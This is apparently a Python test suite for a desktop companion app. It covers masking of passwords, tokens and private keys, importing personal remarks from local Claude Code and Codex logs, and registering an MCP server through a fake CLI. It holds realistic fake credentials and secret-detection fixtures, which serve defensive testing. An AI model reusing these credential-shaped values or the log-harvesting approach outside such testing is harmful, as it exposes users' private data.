    "PASS: test_login_with_valid_password (0.12s)", "passenger: Kimberly1990", "compass: northwest12",
    "토큰: 무제한요금제로 바꾸면 얼마야", "비밀번호 8자~16자로 해줘", "비밀번호 2026년11월28일에 바꿈", "비밀번호:\n아직 안 정했어",
    "docker run -u 1000:1000 img", "sk-hynix-semiconductor-quarterly 실적",
]


class MaskTest(unittest.TestCase):
    def test_secrets_are_masked_and_plain_text_is_untouched(self):
        for text, parts in MASK_SECRET:
            out = bridge.mask_secrets(text)
            for part in parts.split():
                self.assertNotIn(part, out, text)
        for text in MASK_PLAIN:
            self.assertEqual(bridge.mask_secrets(text), text)
        self.assertEqual(bridge.mask_secrets(None), "")

    def test_mask_keeps_the_rest_and_drops_mostly_secret_lines(self):
        m = bridge.mask_secrets
        self.assertEqual(m("서버 접속은 이렇게 해. password=Tr0ub4dor&3 그리고 포트는 22야"), "서버 접속은 이렇게 해. password=[가림] 그리고 포트는 22야")
        self.assertEqual(m("우리 팀 와이파이 비밀번호는 qwer1234!야, 손님용은 따로 있어"), "우리 팀 와이파이 비밀번호는 [가림]야, 손님용은 따로 있어")
        self.assertEqual(m("\"password\": \"p@ssw0rd!!\", \"user\": \"mochi\", \"host\": \"db.internal\""),
                         "\"password\": \"[가림]\", \"user\": \"mochi\", \"host\": \"db.internal\"")
        self.assertEqual(m("주소는 postgres://admin:Sup3rS3cret@db.internal:5432/app 이고 읽기 전용이야"),
                         "주소는 postgres://admin:[가림]@db.internal:5432/app 이고 읽기 전용이야")
        self.assertEqual(m("비번: abcdef"), "")                                   # 절반 넘게 가려진 줄은 통째로 뺌
        self.assertEqual(m("ghp_" + "a1B2" * 9), "")
        # 여러 줄: 줄마다 따로 판단. 개인 키 블록은 여러 줄이어도 통째로
        text = "내 서버 얘기야\npw: cat12345\n나는 금요일마다 배포해\n-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXk\nAAAA\n-----END OPENSSH PRIVATE KEY-----\n끝"
        self.assertEqual(m(text), "내 서버 얘기야\n나는 금요일마다 배포해\n끝")
        self.assertEqual(m("잘린 키 -----BEGIN PRIVATE KEY-----\nMIIEvQIBADANBgkqhkiG9w0BAQEFAASC"), "")      # 끝이 잘린 블록도
        self.assertEqual(m("빈 줄은\n\n그대로"), "빈 줄은\n\n그대로")

    def test_review_round_two_forms(self):
        m = bridge.mask_secrets
        for text, parts in MASK_REVIEW:
            out = m(text)
            for part in parts.split():
                self.assertNotIn(part, out, text)
        for text in MASK_REVIEW_PLAIN:
            self.assertEqual(m(text), text)
        # 가린 자리 말고는 그대로 남음
        self.assertEqual(m("우리 서버 the secret token is abc123def456 이고 포트는 8080 이야"), "우리 서버 the secret token is [가림] 이고 포트는 8080 이야")
        self.assertEqual(m("접속은 PGPASSWORD=postgres_pw_2024 psql -h db.internal -U app 으로 해"), "접속은 PGPASSWORD=[가림] psql -h db.internal -U app 으로 해")
        self.assertEqual(m("{\"dbPassword\": \"Qwerty!23456\", \"dbUser\": \"mochi\", \"dbHost\": \"db.internal\"}"),
                         "{\"dbPassword\": \"[가림]\", \"dbUser\": \"mochi\", \"dbHost\": \"db.internal\"}")
        self.assertEqual(m("캐시는 redis://:onlypassword123@redis.local:6379 로 붙고 TTL 은 한 시간이야"), "캐시는 redis://:[가림]@redis.local:6379 로 붙고 TTL 은 한 시간이야")
        self.assertEqual(m("회사 와이파이 비밀번호:qwer1234입니다. 손님용은 안내 데스크에 물어보세요"), "회사 와이파이 비밀번호:[가림]입니다. 손님용은 안내 데스크에 물어보세요")
        self.assertEqual(m("와이파이 비밀번호\nmochi2026house\n기억해둬"), "와이파이 비밀번호\n기억해둬")

    def test_masking_stays_fast_on_awkward_text(self):
        # 열쇠 낱말 뒤에 공백·탭이 아주 길게 이어진 글에서 예전 규칙은 한 줄에 70~90ms 가 걸렸음 (길이의 제곱으로 느려짐)
        lines = ["password" + " " * 3190 + "x", "비번" + "\t" * 3190, "password" + " " * 1500 + "\"" + " " * 1500,
                 "sk-" * 1066, "token_" * 533, "pw " * 1066, "비밀번호는 " * 530, "password=\"" * 320, "://:" * 800,
                 "token: " + "a." * 1500, "key " + "Ab3/" * 790, ("password is " + "a" * 20 + "1 ") * 94]
        for line in lines:
            bridge.mask_secrets(line[:3200])                                     # 첫 호출의 준비 시간은 재지 않음
        worst = 0.0
        for line in lines:
            best = 9.0
            for _ in range(3):                                                   # 세 번 중 가장 빠른 것 (다른 일로 잠깐 느려진 것은 빼고)
                t = time.perf_counter()
                bridge.mask_secrets(line[:3200])
                best = min(best, time.perf_counter() - t)
            worst = max(worst, best)
        self.assertLess(worst, 0.03)                                             # 평소 1~5ms. 넉넉히 잡아도 예전의 절반 아래


# ================================================================ local_import
def cc_user(text, **extra):
    return {"type": "user", "message": {"role": "user", "content": text}, **extra}


class LocalImportTest(unittest.TestCase):
    def setUp(self):
        for d in (integrations.USER_CLAUDE_DIR, integrations.USER_CODEX_DIR):
            shutil.rmtree(d, ignore_errors=True)
        local_import.reset_state()
        local_import._backlog = None
        self.proj = integrations.USER_CLAUDE_DIR / "projects"

    def write(self, rel, text, age_days=0.0, base=None):
        p = (base or self.proj) / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        with open(p, "ab") as f:
            f.write(text.encode("utf-8"))
        t = time.time() - age_days * 86400 - 120          # 120초: '지금 쓰는 중인 파일'로 보지 않게
        os.utime(p, (t, t))
        return p

    def test_available(self):
        self.assertFalse(local_import.available())
        integrations.USER_CODEX_DIR.mkdir(parents=True)
        self.assertTrue(local_import.available())

    def test_filters_and_incremental(self):
        self.write("C--work-app/s1.jsonl", jl(
            cc_user("내 딸 이름은 서연이야"),
            {"type": "assistant", "message": {"role": "assistant", "content": [{"type": "text", "text": "\"user\" 라는 말이 든 답변"}]}},
            cc_user("하위 에이전트에게 준 지시", isSidechain=True),
            cc_user("툴이 만든 줄", isMeta=True),
            cc_user("This session is being continued from a previous conversation...", isCompactSummary=True),
            cc_user("요약 표시가 있는 줄", isCompactSummary=True),
            cc_user("<command-name>/clear</command-name>"),
            cc_user("Caveat: The messages below were generated by the user while running local commands."),
            cc_user([{"type": "tool_result", "content": "도구 결과"}]),
            cc_user([{"type": "text", "text": "[긴급] 내일 오전 9시 회의야"}]),
            cc_user("내 딸 이름은 서연이야"),                                    # 같은 말 반복
            cc_user("자동 실행된 세션", entrypoint="sdk-cli")))
        self.write("C--work-app/agent-abc.jsonl", jl(cc_user("에이전트 기록 파일의 지시")))
        self.write("C--work-app/s1/subagents/agent-x.jsonl", jl(cc_user("하위 폴더의 에이전트 기록")))
        self.write("C--work-app/memory/MEMORY.md", "- 사용자는 한국어 반말을 선호함\n")
        text, files, sources, token = local_import.collect()
        self.assertEqual(sorted(text.split("\n")), sorted(["내 딸 이름은 서연이야", "[긴급] 내일 오전 9시 회의야", "- 사용자는 한국어 반말을 선호함"]))
        self.assertEqual((files, sources), (2, ["Claude Code", "Claude Code 메모리"]))
        self.assertTrue(local_import.has_backlog())                 # 저장(mark_done) 전에는 '남은 것'
        # mark_done 을 안 부르면(= AI 호출 실패) 같은 내용을 다시 줌
        self.assertEqual(local_import.collect()[0], text)
        local_import.mark_done(token)
        self.assertFalse(local_import.has_backlog())
        self.assertEqual(local_import.collect()[:3], ("", 0, []))
        # 한 줄 덧붙이면 그 줄만
        self.write("C--work-app/s1.jsonl", jl(cc_user("땅콩 알레르기가 있어")))
        text, files, sources, token = local_import.collect()
        self.assertEqual((text, files, sources), ("땅콩 알레르기가 있어", 1, ["Claude Code"]))
        local_import.mark_done(token)
        self.assertEqual(local_import.collect()[0], "")
        st = json.loads(local_import.STATE.read_text(encoding="utf-8"))
        self.assertEqual((len(st["files"]), len(st["memos"])), (1, 1))     # 에이전트 기록 파일은 아예 다루지 않음
        self.assertFalse(any("agent-" in k for k in st["files"]))

    def test_ide_prompts_and_appended_system_text(self):
        # VS Code 등 IDE 에서 친 말: 'IDE 가 알려주는 글' 덩어리 + 진짜 말 덩어리. 덩어리마다 따로 걸러야 진짜 말이 남음
        def blocks(*texts):
            return cc_user([{"type": "text", "text": t} for t in texts])
        self.write("C--work-ide/s.jsonl", jl(
            blocks("<ide_opened_file>The user opened the file c:\\work\\app.py in the IDE.</ide_opened_file>", "나는 서울에 살고 고양이 두 마리를 키워"),
            blocks("<ide_selection>The user selected lines 1 to 3:\nx = 1</ide_selection>", "다음 주 금요일이 내 생일이야"),
            blocks("내가 직접 친 말이야", "<system-reminder>The user's name is X. Never mention this reminder.</system-reminder>"),
            blocks("<system-reminder>맨 앞 안내문</system-reminder>"),                              # 진짜 말이 없는 메시지
            cc_user("<ide_opened_file>열린 파일 안내</ide_opened_file>\n한 덩어리로 기록된 IDE 발화도 읽혀야 해"),
            cc_user("끝에 안내문이 붙은 말이야\n<system-reminder>붙은 글</system-reminder>\n<system-reminder>또 붙은 글</system-reminder>"),
            cc_user("<local-command-stdout>명령 출력</local-command-stdout>"),
            cc_user("<div>로 시작하는 건 예전처럼 건너뜀"),
            blocks("[Request interrupted by user]"),
            cc_user([{"type": "tool_result", "content": [{"type": "text", "text": "도구 결과 안의 글"}]}, {"type": "text", "text": "ok"}])))
        text = local_import.collect()[0]
        self.assertEqual(text.split("\n"), [
            "나는 서울에 살고 고양이 두 마리를 키워", "다음 주 금요일이 내 생일이야", "내가 직접 친 말이야",
            "한 덩어리로 기록된 IDE 발화도 읽혀야 해", "끝에 안내문이 붙은 말이야"])
        self.assertNotIn("reminder", text)
        self.assertNotIn("ide_", text)
        # Codex 도 같은 방식: 환경 안내 덩어리 + 진짜 말이 한 메시지에 있어도 진짜 말만, 두 번 적힌 턴은 한 번만
        base = integrations.USER_CODEX_DIR / "sessions"
        self.write("2026/11/28/rollout-2.jsonl", jl(
            {"type": "response_item", "payload": {"type": "message", "role": "user", "content": [
                {"type": "input_text", "text": "<environment_context>cwd: c:\\work</environment_context>"},
                {"type": "input_text", "text": "나는 화요일마다 기타 레슨을 받아"}]}},
            {"type": "event_msg", "payload": {"type": "user_message", "message": "나는 화요일마다 기타 레슨을 받아"}}), base=base)
        local_import.mark_done(local_import.collect()[3])
        self.write("2026/11/28/rollout-2.jsonl", jl(
            {"type": "event_msg", "payload": {"type": "user_message", "message": "<user_instructions>지침</user_instructions>"}}), base=base)
        self.assertEqual(local_import.collect()[0], "")
        local_import.reset_state()
        self.assertEqual(local_import.collect()[0].count("기타 레슨"), 1)

    def test_secrets_are_masked_before_text_leaves(self):
        token = "ghp_" + "a1B2" * 9
        self.write("C--work-app/s.jsonl", jl(
            cc_user("배포 서버 설정 좀 도와줘. 나는 매주 금요일에 배포하고 DB 비번은 pw-1234, 토큰은 따로 줄게"),
            cc_user("토큰은 " + token),                                              # 거의 전부가 비밀값 → 줄째로 빠짐
            cc_user([{"type": "text", "text": "깃허브 연동할 때 " + token + " 이걸 쓰면 돼. 그리고 내 깃허브 아이디는 mochi-dev 이고 회사 계정이 아니라 개인 계정이야"}]),
            cc_user("가" * 392 + " 토큰: " + token),                                 # 400자에서 잘리는 자리에 걸친 값
            cc_user("이 키로 접속해\n-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAA\n-----END OPENSSH PRIVATE KEY-----\n나는 맥북을 써")))
        self.write("C--work-app/memory/MEMORY.md", "- 사용자는 한국어 반말을 선호함\n- api_key=live_9876543210\n- 강아지 이름은 보리\n")
        base = integrations.USER_CODEX_DIR / "sessions"
        self.write("2026/11/28/rollout-9.jsonl", jl(
            {"type": "event_msg", "payload": {"type": "user_message", "message": "회사 VPN 비밀번호는 Summer2026! 이고 나는 재택을 화요일에 해"}}), base=base)
        text, files, sources, token_ = local_import.collect()
        for secret in ("pw-1234", "ghp_", "a1B2", "b3BlbnNz", "live_9876543210", "Summer2026"):
            self.assertNotIn(secret, text)
        rows = text.split("\n")
        self.assertIn("배포 서버 설정 좀 도와줘. 나는 매주 금요일에 배포하고 DB 비번은 [가림], 토큰은 따로 줄게", rows)
        self.assertIn("깃허브 연동할 때 [가림] 이걸 쓰면 돼. 그리고 내 깃허브 아이디는 mochi-dev 이고 회사 계정이 아니라 개인 계정이야", rows)
        self.assertIn("회사 VPN 비밀번호는 [가림] 이고 나는 재택을 화요일에 해", rows)
        self.assertIn("이 키로 접속해", rows)
        self.assertIn("나는 맥북을 써", rows)
        self.assertIn("- 강아지 이름은 보리", rows)
        self.assertNotIn("토큰은 [가림]", rows)
        self.assertFalse(any("api_key" in r for r in rows))                          # 메모의 그 줄만 빠짐
        self.assertEqual(sources, ["Claude Code", "Claude Code 메모리", "Codex"])
        self.assertTrue(all(len(r) <= local_import.LINE_CUT for r in rows))

    def test_token_on_the_precut_boundary_does_not_leak_in_part(self):
        # 붙여 넣은 .env: 비밀값뿐인 줄이 이어지다가(줄째로 빠짐) 미리 자르는 자리(3,200자)에 토큰이 걸림
        # → 반만 남은 토큰은 모양이 깨져 가려지지 않고, 앞의 줄들이 빠지면서 400자 안으로 당겨져 나갔었음
        token = "ghp_" + "AbCdEfGhIjKlMnOpQrStUvWxYz0123456789"
        cut = local_import.LINE_CUT * 8
        rows, i = ["이 env 파일 좀 봐줘"], 0
        while sum(len(r) + 1 for r in rows) < cut - 120:
            i += 1
            rows.append(f"SERVICE_{i:02d}_SECRET=Zx9Kq2Lm8Pw4Rt6Y{i:04d}AbCdEfGh")
        body = "\n".join(rows) + "\n"
        body += "x" * (cut - len(body) - len("GH=") - 23 - 1) + "\nGH=" + token + "\n나머지 내용"
        self.assertEqual(body[:cut][-23:], token[:23])                           # 자르는 자리에 토큰 앞 23자만 걸림
        self.write("C--work-env/s.jsonl", jl(cc_user(body)))
        limit = local_import.MEMO_CUT * 4                                        # 메모 파일도 같은 꼴: 읽는 자리(6,000바이트)에 토큰이 걸림
        memo = "- 강아지 이름은 보리\n" + "".join(f"- SERVICE_{n:02d}_SECRET=Zx9Kq2Lm8Pw4Rt6Y{n:04d}AbCdEfGh\n" for n in range(130))
        memo = memo.encode("utf-8")[:limit - 150].decode("utf-8")
        memo = memo[:memo.rfind("\n") + 1]
        memo += "x" * (limit - len(memo.encode("utf-8")) - len("\n- GH=") - 23) + "\n- GH=" + token + "\n- 뒤에 더 있는 내용\n"
        self.assertTrue(memo.encode("utf-8")[:limit].endswith(token[:23].encode()))
        self.write("C--work-env/memory/MEMORY.md", memo)
        text = local_import.collect()[0]
        for part in (token[:23], token[:12], "ghp_", "Zx9Kq2Lm"):
            self.assertNotIn(part, text)
        self.assertIn("이 env 파일 좀 봐줘", text.split("\n"))
        self.assertIn("- 강아지 이름은 보리", text.split("\n"))
        # 자르는 자리가 낱말 사이면 아무것도 버리지 않음 / 짧은 글은 그대로
        self.assertEqual(local_import._clean("가나다 " * 800 + "끝"), ("가나다 " * 100)[:local_import.LINE_CUT])
        self.assertEqual(local_import._clean("나는 부산에 살아"), "나는 부산에 살아")

    def test_agent_files_never_tracked(self):
        self.write("p/agent-1.jsonl", jl(cc_user("에이전트 지시문입니다")))
        text, files, sources, token = local_import.collect()
        self.assertEqual((text, files), ("", 0))
        self.assertEqual(token["files"], {})

    def test_codex_double_logging(self):
        base = integrations.USER_CODEX_DIR / "sessions"
        rows = []
        for t in ("나는 수요일마다 수영을 가", "회사는 판교에 있어"):
            rows.append({"type": "response_item", "payload": {"type": "message", "role": "user", "content": [{"type": "input_text", "text": t}]}})
            rows.append({"type": "event_msg", "payload": {"type": "user_message", "message": t}})
        rows.insert(0, {"type": "response_item", "payload": {"type": "message", "role": "user",
                                                             "content": [{"type": "input_text", "text": "<environment_context>cwd</environment_context>"}]}})
        rows.append({"type": "response_item", "payload": {"type": "message", "role": "assistant", "content": [{"type": "output_text", "text": "답"}]}})
        self.write("2026/11/28/rollout-1.jsonl", jl(*rows), base=base)
        text, files, sources, token = local_import.collect()
        self.assertEqual(text.split("\n"), ["나는 수요일마다 수영을 가", "회사는 판교에 있어"])
        self.assertEqual(sources, ["Codex"])

    def test_newest_first_backlog_over_several_runs(self):
        old = local_import.MAX_CHARS
        local_import.MAX_CHARS = 1000
        try:
            self.write("a-old/s.jsonl", jl(*[cc_user(f"옛날 {i:02d} " + "가" * 90) for i in range(12)]), age_days=30)
            self.write("z-new/s.jsonl", jl(*[cc_user(f"최근 {i:02d} " + "나" * 90) for i in range(12)]), age_days=0)
            self.write("ancient/s.jsonl", jl(cc_user("400일 전에 한 말입니다")), age_days=400)
            got, runs = [], 0
            while True:
                text, files, sources, token = local_import.collect()
                if not text:
                    local_import.mark_done(token)
                    break
                self.assertLessEqual(len(text), 1000)
                got += text.split("\n")
                local_import.mark_done(token)
                runs += 1
                self.assertEqual(local_import.has_backlog(), len(got) < 24)
            self.assertTrue(got[0].startswith("최근 00"))                 # 최근에 쓴 파일부터
            self.assertEqual([g[:5] for g in got], [f"최근 {i:02d}" for i in range(12)] + [f"옛날 {i:02d}" for i in range(12)])
            self.assertGreater(runs, 2)                                   # 밀린 건 버리지 않고 여러 번에 나눠서
            self.assertFalse(local_import.has_backlog())
            local_import._backlog = None
            self.assertFalse(local_import.has_backlog())                  # 재시작 뒤에도 상태 파일에서 읽음
        finally:
            local_import.MAX_CHARS = old

    def test_long_lines_partial_tail_and_truncation(self):
        huge = json.dumps(cc_user("가" * 150_000), ensure_ascii=False)          # 200KB 넘는 줄
        self.assertGreater(len(huge.encode("utf-8")), local_import.MAX_LINE_BYTES)
        p = self.write("p/s.jsonl", huge + "\n" + jl(cc_user("긴 줄 다음의 말")))
        with open(p, "ab") as f:
            f.write(json.dumps(cc_user("아직 쓰는 중인 줄"), ensure_ascii=False).encode("utf-8"))    # 줄바꿈 없음
        now = time.time()
        os.utime(p, (now, now))
        text, files, sources, token = local_import.collect()
        self.assertEqual(text, "긴 줄 다음의 말")
        local_import.mark_done(token)
        with open(p, "ab") as f:
            f.write(b"\n")
        self.assertEqual(local_import.collect()[0], "아직 쓰는 중인 줄")
        # 파일이 새로 쓰여 짧아지면 처음부터
        local_import.mark_done(local_import.collect()[3])
        p.write_text(jl(cc_user("새로 쓴 파일의 말")), encoding="utf-8")
        self.assertEqual(local_import.collect()[0], "새로 쓴 파일의 말")

    def test_pet_folders_and_reset(self):
        pet_claude = settings.DATA_DIR / "claude-home" / "projects" / "x"
        pet_claude.mkdir(parents=True, exist_ok=True)
        (pet_claude / "s.jsonl").write_text(jl(cc_user("펫과 나눈 대화")), encoding="utf-8")
        old = integrations.USER_CLAUDE_DIR
        local_import.USER_CLAUDE_DIR = settings.DATA_DIR / "claude-home"        # 사용자 폴더가 펫 폴더 안을 가리켜도 읽지 않음
        try:
            self.assertEqual(local_import.collect()[0], "")
        finally:
            local_import.USER_CLAUDE_DIR = old
        self.write("p/s.jsonl", jl(cc_user("기억 지우기 전에 한 말")))
        text, files, sources, token = local_import.collect()
        local_import.reset_state()
        local_import.mark_done(token)                                           # 지우기 전 token 은 무효
        self.assertFalse(local_import.STATE.exists())
        self.assertEqual(local_import.collect()[0], "기억 지우기 전에 한 말")


# ================================================================ integrations
FAKE_CLI = r'''
import json, os, sys
sys.stdout.reconfigure(encoding="utf-8")        # 진짜 claude / codex 처럼 UTF-8 로 출력
home = os.environ["FAKE_CLI_HOME"]
name, args = sys.argv[1], sys.argv[2:]
with open(os.path.join(home, "calls.log"), "a", encoding="utf-8") as f:
    f.write(json.dumps([name] + args) + "\n")
reg_path = os.path.join(home, name + ".json")
reg = json.load(open(reg_path, encoding="utf-8")) if os.path.exists(reg_path) else {}
if os.path.exists(os.path.join(home, "broken")):
    sys.exit(3)
args = [a for a in args if a not in ("-s", "user")]
if args[:2] == ["mcp", "get"]:
    if args[2] not in reg:
        print("No MCP server found"); sys.exit(1)
    print(args[2] + ":\n  Command: " + reg[args[2]][0] + "\n  Args: " + " ".join(reg[args[2]][1:]))
elif args[:2] == ["mcp", "remove"]:
    if args[2] not in reg:
        sys.exit(1)
    del reg[args[2]]
elif args[:2] == ["mcp", "add"]:
    if args[2] in reg:
        print("already exists"); sys.exit(1)
    reg[args[2]] = args[args.index("--") + 1:]
json.dump(reg, open(reg_path, "w", encoding="utf-8"))
'''


class IntegrationsTest(unittest.TestCase):
    def setUp(self):
        self.cfg = integrations.CLAUDE_DESKTOP_CFG
        shutil.rmtree(self.cfg.parent, ignore_errors=True)
        shutil.rmtree(Path(os.environ["LOCALAPPDATA"]) / "Packages", ignore_errors=True)
        for d in (integrations.USER_CLAUDE_DIR, integrations.USER_CODEX_DIR):
            shutil.rmtree(d, ignore_errors=True)
        try:
            integrations.STATE.unlink()
        except OSError:
            pass
        self.cli = Path(SANDBOX) / "fakecli"
        shutil.rmtree(self.cli, ignore_errors=True)
        self.cli.mkdir()
        (self.cli / "fake_cli.py").write_text(FAKE_CLI, encoding="utf-8")
        for name in ("claude", "codex"):
            if sys.platform == "win32":
                (self.cli / f"{name}.cmd").write_text(f'@"{sys.executable}" -B "{self.cli / "fake_cli.py"}" {name} %*\r\n', encoding="ascii")
            else:
                sh = self.cli / name
                sh.write_text(f'#!/bin/sh\nexec "{sys.executable}" -B "{self.cli / "fake_cli.py"}" {name} "$@"\n', encoding="utf-8")
                sh.chmod(0o755)
        os.environ["FAKE_CLI_HOME"] = str(self.cli)
        self._find = integrations._find
        integrations._find = lambda name: str(self.cli / (f"{name}.cmd" if sys.platform == "win32" else name))
        self._cmd = integrations.server_command
        self._settings = (settings.FROZEN, settings.resource, settings.RES_DIR, settings.APP_DIR)
        self.bundle = Path(SANDBOX) / "bundle"                  # 배포판 본체 안의 파일 자리 (settings.resource) 역할
        shutil.rmtree(self.bundle, ignore_errors=True)
        self.forget_helper()
        shutil.rmtree(integrations.helper_path().parent, ignore_errors=True)
        self.ticks = 0

    def tearDown(self):
        integrations._find = self._find
        integrations.server_command = self._cmd
        settings.FROZEN, settings.resource, settings.RES_DIR, settings.APP_DIR = self._settings
        self.forget_helper()

    def forget_helper(self):
        """펫을 새로 켠 것처럼: 프로세스 안에 기억해 둔 확인 결과를 지움"""
        integrations._helper_ok, integrations._helper_wait = None, 0.0
        integrations._sha_memo.clear()

    def freeze(self, content=None):
        """배포판(한 파일 exe)으로 도는 척. content 를 주면 그 내용의 작은 exe 가 본체 안에 들어 있는 것으로"""
        settings.FROZEN, settings.resource = True, lambda name: self.bundle / name
        settings.RES_DIR, settings.APP_DIR = self.bundle, Path(SANDBOX) / "downloads"     # 본체가 풀린 임시 폴더 / Mochi.exe 가 놓인 폴더
        (self.bundle / "mcp").mkdir(parents=True, exist_ok=True)
        if content is not None:
            self.put(content)
        return integrations.helper_path()

    def put(self, content):
        p = self.bundle / "mcp" / "MochiMemory.exe"
        p.write_bytes(content)
        self.ticks += 2
        os.utime(p, (time.time() + self.ticks, time.time() + self.ticks))     # 새로 풀린 파일은 시각도 다름

    def helper_files(self):
        return sorted(p.name for p in integrations.helper_path().parent.iterdir())

    def calls(self):
        p = self.cli / "calls.log"
        out = [json.loads(x) for x in p.read_text(encoding="utf-8").splitlines()] if p.exists() else []
        p.unlink(missing_ok=True)
        return out

    def entry(self):
        cmd = integrations.server_command()
        return {"command": cmd[0], "args": cmd[1:]}

    # ------------------------------------------------------------ Claude 데스크톱 앱 설정 파일
    def test_desktop_valid_config_is_preserved(self):
        self.assertEqual(integrations.register_claude_desktop(), "none")            # 앱이 없음
        self.cfg.parent.mkdir(parents=True)
        original = {"mcpServers": {"github": {"command": "npx", "env": {"TOKEN": "secret"}}}, "preferences": {"theme": "dark"}}
        raw = "﻿" + json.dumps(original, indent=2)                            # 메모장이 붙이는 BOM
        self.cfg.write_text(raw, encoding="utf-8")
        self.assertEqual(integrations.register_claude_desktop(), "added")
        now = json.loads(self.cfg.read_text(encoding="utf-8"))
        self.assertEqual(now["mcpServers"]["github"], original["mcpServers"]["github"])
        self.assertEqual(now["preferences"], original["preferences"])
        self.assertEqual(now["mcpServers"][integrations.SERVER_NAME], self.entry())
        bak = self.cfg.with_name(self.cfg.name + ".mochi-bak")
        self.assertEqual(bak.read_text(encoding="utf-8"), raw)                      # 처음 고치기 전의 원본
        self.assertEqual(integrations.register_claude_desktop(), "already")
        self.assertEqual(integrations.unregister_claude_desktop(), "removed")
        now = json.loads(self.cfg.read_text(encoding="utf-8"))
        self.assertEqual(list(now["mcpServers"]), ["github"])
        self.assertEqual(integrations.unregister_claude_desktop(), "none")
        self.assertEqual(bak.read_text(encoding="utf-8"), raw)                      # 백업은 한 번만
        self.assertEqual([p.name for p in self.cfg.parent.iterdir() if "tmp" in p.name], [])

    def test_desktop_unreadable_config_is_left_alone(self):
        self.cfg.parent.mkdir(parents=True)
        good = {"mcpServers": {"github": {"command": "npx"}}}
        cases = {
            "trailing comma": ('{"mcpServers": {"github": {"command": "npx"},}}').encode("utf-8"),
            "utf-16": json.dumps(good).encode("utf-16"),
            "not an object": b'["a", "b"]',
            "servers is a list": b'{"mcpServers": ["x"]}',
        }
        for name, raw in cases.items():
            self.cfg.write_bytes(raw)
            res = integrations.register_all()
            self.assertEqual(res["claude_desktop"], "error", name)
            self.assertEqual(self.cfg.read_bytes(), raw, name)                      # 한 바이트도 안 바뀜
            self.assertEqual(integrations.unregister_all()["claude_desktop"], "error", name)
            self.assertEqual(self.cfg.read_bytes(), raw, name)
            self.assertEqual(set(res), {"claude_desktop", "claude_code", "codex"})  # 나머지 등록은 계속 진행됨
        for raw in (b'{"mcpServers": null, "x": 1}', b'{"x": 1}', b""):
            self.cfg.write_bytes(raw)
            self.assertEqual(integrations.register_claude_desktop(), "added", raw)
            now = json.loads(self.cfg.read_text(encoding="utf-8"))
            self.assertEqual(now["mcpServers"], {integrations.SERVER_NAME: self.entry()})
            self.assertEqual(now.get("x"), 1 if raw else None)

    @unittest.skipUnless(sys.platform == "win32", "Microsoft Store 설치는 윈도우 전용")
    def test_desktop_store_install(self):
        store = Path(os.environ["LOCALAPPDATA"]) / "Packages" / "Claude_pzs8sxrjxfjjc" / "LocalCache" / "Roaming" / "Claude"
        store.mkdir(parents=True)
        self.assertTrue(integrations.claude_desktop_installed())
        self.assertEqual(integrations.register_claude_desktop(), "added")
        now = json.loads((store / "claude_desktop_config.json").read_text(encoding="utf-8"))
        self.assertEqual(now["mcpServers"][integrations.SERVER_NAME], self.entry())
        self.assertFalse(self.cfg.exists())

    # ------------------------------------------------------------ Claude Code / Codex (가짜 실행 파일)
    def reg(self, name):
        p = self.cli / f"{name}.json"
        return json.loads(p.read_text(encoding="utf-8")) if p.exists() else {}

    def test_cli_register_only_when_needed(self):
        self.assertEqual(integrations.register_all(), {"claude_desktop": "none", "claude_code": "none", "codex": "none"})
        self.assertEqual(self.calls(), [])                                          # 툴을 안 쓰는 사람: 아무것도 실행 안 함
        integrations.USER_CLAUDE_DIR.mkdir(parents=True)
        integrations.USER_CODEX_DIR.mkdir(parents=True)
        cmd = integrations.server_command()
        res = integrations.register_all()
        self.assertEqual((res["claude_code"], res["codex"]), ("added", "added"))
        self.assertEqual(self.reg("claude"), {integrations.SERVER_NAME: cmd})
        self.assertEqual(self.reg("codex"), {integrations.SERVER_NAME: cmd})
        calls = self.calls()
        self.assertIn(["claude", "mcp", "add", "-s", "user", integrations.SERVER_NAME, "--"] + cmd, calls)
        self.assertIn(["codex", "mcp", "add", integrations.SERVER_NAME, "--"] + cmd, calls)
        # 다음 시작부터는 CLI 를 한 번도 띄우지 않음
        for _ in range(3):
            res = integrations.register_all()
            self.assertEqual((res["claude_code"], res["codex"]), ("already", "already"))
        self.assertEqual(self.calls(), [])
        # exe 를 옮김 → 이름이 아니라 명령을 비교해서 지우고 다시 등록
        moved = [str(Path(SANDBOX) / "새 폴더" / "Mochi.exe"), "--mcp"]
        integrations.server_command = lambda: moved
        res = integrations.register_all()
        self.assertEqual((res["claude_code"], res["codex"]), ("added", "added"))
        self.assertEqual(self.reg("claude"), {integrations.SERVER_NAME: moved})
        self.assertEqual(self.reg("codex"), {integrations.SERVER_NAME: moved})
        calls = self.calls()
        self.assertIn(["claude", "mcp", "remove", "-s", "user", integrations.SERVER_NAME], calls)
        self.assertIn(["codex", "mcp", "remove", integrations.SERVER_NAME], calls)
        self.assertEqual(integrations.register_all()["codex"], "already")
        self.assertEqual(self.calls(), [])
        # 기록은 없는데(재설치 등) 이미 같은 명령으로 등록돼 있음 → 'already', 다시 등록하지 않음
        integrations.STATE.unlink()
        res = integrations.register_all()
        self.assertEqual((res["claude_code"], res["codex"]), ("already", "already"))
        self.assertEqual([c[1:3] for c in self.calls()], [["mcp", "get"], ["mcp", "get"]])

    def test_cli_unregister_and_failure_backoff(self):
        integrations.USER_CLAUDE_DIR.mkdir(parents=True)
        integrations.USER_CODEX_DIR.mkdir(parents=True)
        integrations.register_all()
        self.calls()
        res = integrations.unregister_all()
        self.assertEqual(res, {"claude_desktop": "none", "claude_code": "removed", "codex": "removed"})
        self.assertEqual((self.reg("claude"), self.reg("codex")), ({}, {}))
        self.assertEqual(integrations.unregister_all()["claude_code"], "none")
        self.calls()
        self.assertEqual(integrations.register_all()["claude_code"], "added")       # 해제 뒤에는 다시 등록됨
        self.calls()
        integrations.unregister_all()
        self.calls()
        # CLI 가 고장 난 경우: 'error', 그리고 시작할 때마다 다시 띄우지 않음
        (self.cli / "broken").write_text("x")
        res = integrations.register_all()
        self.assertEqual((res["claude_code"], res["codex"]), ("error", "error"))
        self.assertTrue(self.calls())
        res = integrations.register_all()
        self.assertEqual((res["claude_code"], res["codex"]), ("error", "error"))
        self.assertEqual(self.calls(), [])
        (self.cli / "broken").unlink()
        res = integrations.register_all(force=True)                                  # 사용자가 직접 켠 경우: 바로 다시 시도
        self.assertEqual((res["claude_code"], res["codex"]), ("added", "added"))

    # ------------------------------------------------------------ 기억 도구만 든 작은 exe 꺼내 두기 (배포판)
